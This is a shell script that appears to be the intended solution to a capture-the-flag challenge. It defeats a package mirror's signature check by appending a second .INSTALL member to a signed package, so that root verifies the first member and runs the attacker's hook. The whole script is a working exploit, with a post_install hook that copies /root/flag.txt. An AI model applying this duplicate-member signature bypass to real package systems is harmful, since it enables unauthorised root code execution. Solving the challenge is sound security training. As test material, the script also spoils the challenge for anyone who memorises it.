#!/bin/sh
# Intended solution. Run as builder inside the challenge container.
#
# The verifier hashes the FIRST member named .INSTALL, bsdtar leaves the LAST one on disk,
# and the unlisted-file check compares names only. So we append a second .INSTALL to a
# genuinely signed package that already ships one.
set -eu

PKG=alpha-motd
FILE=$(awk -v p="$PKG" '$0 == "%NAME%" {getline; n = $0} $0 == "%FILENAME%" {getline; if (n == p) print}' \
	/srv/mirror/repo/core.db)
CACHE=/var/cache/mirror/pkg
WORK=$(mktemp -d)
cd "$WORK"

# 1. start from the real signed package; -r only works on an uncompressed tar
cp "/srv/mirror/repo/$FILE" pkg.tar.xz
xz -d pkg.tar.xz

# 2. append our own .INSTALL after the signed one
mkdir evil
cat > evil/.INSTALL <<'EOF'
post_install() {
	cp /root/flag.txt /tmp/flag.txt
	chmod 644 /tmp/flag.txt
}
EOF
bsdtar -rf pkg.tar -C evil .INSTALL
echo "[*] members of the tampered package:"
bsdtar -tf pkg.tar | sed 's/^/    /'

# 3. recompress and pre-seed the cache under the expected filename
xz pkg.tar
rm -f "$CACHE/$FILE"
cp pkg.tar.xz "$CACHE/$FILE"

# 4. root verifies the first .INSTALL and runs the last one
sudo mirror install "$PKG"
rm -rf "$WORK" "$CACHE/$FILE"
echo "[+] flag: $(cat /tmp/flag.txt)"
